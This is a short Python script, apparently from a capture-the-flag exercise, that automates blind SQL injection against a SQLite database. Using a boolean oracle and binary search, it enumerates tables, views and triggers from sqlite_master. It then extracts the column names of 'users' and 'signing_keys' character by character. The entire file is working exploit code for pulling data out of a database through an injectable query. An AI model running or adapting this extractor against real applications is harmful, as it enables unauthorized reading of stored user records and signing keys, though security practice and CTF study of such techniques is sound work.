import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.5); return r
def integer(expr, lo=0, hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
def extract_str(expr, ord_lo=32, ord_hi=126, maxlen=400):
    L=integer(f"length({expr})",0,maxlen)
    out=[]
    for i in range(1,L+1):
        lo,hi=ord_lo,ord_hi
        while lo<hi:
            mid=(lo+hi)//2
            if o(f"unicode(substr({expr},{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out.append(chr(lo)); print("  ",i,L,repr(''.join(out)),flush=True)
    return ''.join(out)
for t in ["table","view","trigger"]:
    c=integer(f"SELECT count(*) FROM sqlite_master WHERE type='{t}'",0,100)
    print(f"count {t} = {c}", flush=True)
    if c>0:
        g=f"SELECT group_concat(name,',') FROM sqlite_master WHERE type='{t}'"
        s=extract_str(g); print(f"NAMES {t}: {s}", flush=True)
print("== columns users ==", flush=True)
for tbl in ["users","signing_keys"]:
    n=integer(f"SELECT count(*) FROM pragma_table_info('{tbl}')",0,50)
    print(tbl,"col count",n,flush=True)
    if n>0:
        g=f"SELECT group_concat(name,',') FROM pragma_table_info('{tbl}')"
        print(tbl,"cols:",extract_str(g),flush=True)
print("DONE")
